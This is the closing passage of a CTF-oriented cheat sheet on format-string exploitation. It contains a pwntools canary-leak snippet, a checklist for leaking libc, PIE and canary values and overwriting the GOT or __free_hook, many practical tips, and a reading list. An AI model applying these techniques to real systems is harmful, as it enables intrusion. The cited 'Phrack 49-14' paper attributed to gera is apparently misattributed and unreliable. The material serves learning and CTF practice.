payload = b'%17$llx'                                # 8-byte hex
io.sendline(payload)
out = io.recvline().decode().strip()
canary = int(out, 16)
```

---

## 19. Pre-attack recon checklist (every challenge)

1. **Identify `printf` (or family) call with user-controlled FIRST arg.**
2. **Send `AAAA.%1$p.%2$p...%20$p` → find offset.**
3. **Mass-leak: identify libc / stack / PIE / canary in slots.**
4. **Compute libc base / PIE base / canary value.**
5. **Decide attack:**
   - Want shell? → write to GOT (no Full RELRO) or `__free_hook` (pre-2.34).
   - Want flag read? → use `%s` to dereference flag-pointer.
   - Want code exec via ROP? → leak canary + saved-RIP, then chain with separate BoF (you may need a BoF on a different sink).
6. **Use pwntools `fmtstr_payload`** unless filter blocks it.
7. **Test locally with the EXACT libc** the remote uses.
8. **For multi-stage**: figure out which stage gives leak + which does write.

---

## 20. Common gotchas & one-liners

- **Always start with `AAAAAAAA.%p.%p.%p...`** to find offset.
- **64-bit pointers have null bytes** → put address at END of payload.
- **`%n` blocked by FORTIFY_SOURCE** → check `checksec`; if FORTIFY enabled, design for read-only.
- **First 5 specifiers on 64-bit read REGISTERS, not stack** — your stack data starts at slot 6+.
- **`%c` is the shortest counter increment** — `%500c` adds 500 to byte count for `%n`.
- **For huge values** (>0xffff), prefer `%hn` (2-byte chunks) over `%n` (4-byte chunks).
- **Byte-by-byte writes (`%hhn`) avoid huge counter prints**.
- **The `numbwritten` argument** to `fmtstr_payload` accounts for prefix already printed.
- **pwntools `fmtstr_payload`** sometimes produces longer payloads than hand-crafted — manual is shorter when length-limited.
- **For one-shot FSB**: combine the leak and the write — output gives leak, side effects do writes.
- **If `%s` crashes**: the slot value is not a valid pointer — adjust offset.
- **`%p` prints `(nil)` for NULL**, not `0x0`. Parse accordingly.
- **`%p` strips leading zeros** (e.g., `0x40` instead of `0x0000000000000040`).
- **For canary leak**: look for value ending in `00` byte; 64-bit canary on Linux always has byte[0]=00.
- **Canary leaked? Use it in a separate BoF.** FSB rarely overflows itself.
- **For chains: use the FSB iteratively** — leak first, write second, jump third.
- **pwntools `FmtStr` class** automates everything if you can re-execute the binary.
- **For `sprintf(buf, ...)`**: output goes to buf; observe by reading buf later.
- **Sometimes the offset varies** between local and remote → write code to find it dynamically.
- **`%p` on glibc 2.27+ prints `(nil)` for NULL on stack** — that's a slot you can use freely (no fork issues).
- **`%S` (capital)** is for wide-char strings — sometimes useful when `%s` blocked.
- **Check `__printf_chk`** in disasm: if present, `%n` to writable mem is blocked.
- **For ASLR-disabled local debugging**: `setarch -R ./chal` keeps addresses stable.
- **Save the payload** that works locally — replicate exactly for remote.
- **For Go binaries**: `fmt.Printf(s)` is vuln if `s` is user-controlled. Less common but real.
- **For Windows / cmd.exe**: `%n` doesn't apply the same way; less FSB-friendly.
- **Remember**: `printf` writes to stdout; if redirected, you lose visibility — use `dprintf` analog.

---

## 21. Sources / further reading

- **pwn.college** — Format String module. Hands-on labs.
- **Nightmare** (guyinatuxedo.github.io) — Format string chapter; gentle.
- **LiveOverflow YouTube** — visual explanation.
- **CTF101 — Format String Vulnerability**.
- **HackTricks /binary-exploitation/format-strings** — reference.
- **scwuaptx's CTF blog** — many writeups.
- **Pwntools docs `fmtstr_payload`** — formal documentation.
- **PicoCTF**, **OverTheWire Behemoth/Utumno** — practice.
- **CTFtime "format string" tagged writeups**.
- **scut.org/exploits/format-string** — classic paper (pre-modern but foundational).
- **Phrack 49-14 "Format string attacks"** by gera — the original 2001 paper.
- **how2heap doesn't cover FSB** — it's a separate skill set, but every heap exploit often *starts* with an FSB leak.
- **Brad Spengler / grsecurity FSB writeups** — kernel-level FSB.
- **AngelBoy HITCON training** — has FSB segment.

---

**Print this. Drill the §3 offset-find + §11 pwntools `fmtstr_payload` + §16 decision tree until you can find offset, leak libc/canary/PIE, and write to GOT in <10 minutes. Hard FSB CTF = the same `fmtstr_payload(offset, {target: value})` you already know, behind one more filter layer. The progression: find offset → leak libc → leak canary → leak PIE → write to `__free_hook` or GOT → trigger. One FSB call can deliver everything if you pack the payload cleverly.**
